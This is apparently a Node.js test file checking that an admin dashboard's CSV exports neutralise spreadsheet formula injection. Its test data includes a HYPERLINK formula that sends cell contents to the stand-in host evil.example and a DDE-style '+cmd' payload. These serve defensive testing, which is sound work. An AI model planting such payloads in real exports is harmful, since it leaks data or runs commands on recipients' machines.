import assert from 'node:assert/strict';
import { readFileSync } from 'node:fs';
import test from 'node:test';

import { exportSelectedApprovals } from '../../resources/js/admin-awaiting-approval/services/adminApprovalsApi.js';
import { csvCell } from '../../resources/js/admin-shared/csvCell.js';

const read = (path) => readFileSync(new URL(`../../${path}`, import.meta.url), 'utf8');

const FORMULA = '=HYPERLINK("http://evil.example/?"&A1,"Open")';

// Runs a browser-side export with the download plumbing stubbed out and
// returns the CSV text it would have saved.
function captureCsv(run) {
    const original = { Blob: globalThis.Blob, document: globalThis.document, createObjectURL: URL.createObjectURL, revokeObjectURL: URL.revokeObjectURL };
    let csv = null;

    globalThis.Blob = class {
        constructor(parts) {
            csv = parts.join('');
        }
    };
    globalThis.document = {
        createElement: () => ({ click() {}, remove() {} }),
        body: { appendChild() {} },
    };
    URL.createObjectURL = () => 'blob:test';
    URL.revokeObjectURL = () => {};

    try {
        run();
    } finally {
        globalThis.Blob = original.Blob;
        globalThis.document = original.document;
        URL.createObjectURL = original.createObjectURL;
        URL.revokeObjectURL = original.revokeObjectURL;
    }

    return csv;
}

test('text starting with a formula character is prefixed', () => {
    assert.equal(csvCell('=HYPERLINK("http://x")'), '\'=HYPERLINK("http://x")');
    assert.equal(csvCell("+cmd|' /C calc'!A0"), "'+cmd|' /C calc'!A0");
    assert.equal(csvCell('-2+3'), "'-2+3");
    assert.equal(csvCell('@SUM(A1)'), "'@SUM(A1)");
    assert.equal(csvCell('\t=1+1'), "'\t=1+1");
    assert.equal(csvCell('\r=1+1'), "'\r=1+1");
    assert.equal(csvCell('+447700900123'), "'+447700900123");
    assert.equal(csvCell('-1e5'), "'-1e5");
});

test('ordinary text, numbers and empty values are left alone', () => {
    assert.equal(csvCell('Ada Lovelace'), 'Ada Lovelace');
    assert.equal(csvCell('a=b'), 'a=b');
    assert.equal(csvCell(''), '');
    assert.equal(csvCell(null), null);
    assert.equal(csvCell(undefined), undefined);
    assert.equal(csvCell(42), 42);
    assert.equal(csvCell(-12.5), -12.5);
    assert.equal(csvCell('-12.50'), '-12.50');
    assert.equal(csvCell('-3'), '-3');
    assert.equal(csvCell('-'), '-');
});

test('Export selected on Awaiting Approval writes a formula gym name as text', () => {
    const csv = captureCsv(() => exportSelectedApprovals([{
        user: { name: '@SUM(A1)', email: 'owner@example.com' },
        role_label: 'Gym owner',
        gym: { name: FORMULA, plan_name: 'Starter' },
        status_label: 'Pending',
        risk_label: 'Low',
        submitted_label: '2 hours ago',
    }]));

    const [header, row] = csv.split('\n');

    assert.equal(header, '"Name","Email","Role","Gym","Plan","Status","Risk","Submitted"');
    assert.equal(
        row,
        '"\'@SUM(A1)","owner@example.com","Gym owner","\'=HYPERLINK(""http://evil.example/?""&A1,""Open"")","Starter","Pending","Low","2 hours ago"',
    );
});

test('Export selected keeps the "-" placeholder for a signup with no gym', () => {
    const csv = captureCsv(() => exportSelectedApprovals([{ user: { name: 'Ada', email: 'ada@example.com' } }]));

    assert.equal(csv.split('\n')[1], '"Ada","ada@example.com","","-","Not assigned","","",""');
});

test('the support ticket export passes every cell through the guard', () => {
    const source = read('resources/js/admin-support-centre/SupportCentrePage.jsx');

    assert.match(source, /import \{ csvCell \} from '\.\.\/admin-shared\/csvCell\.js';/);
    assert.match(source, /row\.map\(\(cell\) => `"\$\{String\(csvCell\(cell\) \?\? ''\)\.replaceAll\('"', '""'\)\}"`\)/);
});

test('the revenue-by-gym export guards the gym name and quotes carriage returns', () => {
    const source = read('resources/js/admin-revenue-reports/components/GymTable.jsx');

    assert.match(source, /import \{ csvCell \} from '\.\.\/\.\.\/admin-shared\/csvCell\.js';/);
    assert.match(source, /const cells = \[csvCell\(gym\.name\)\];/);
    // An unquoted carriage return starts a new spreadsheet row, which would put
    // whatever follows it at the start of a cell.
    assert.match(source, /\/\[",\\r\\n\]\/\.test\(text\)/);
});
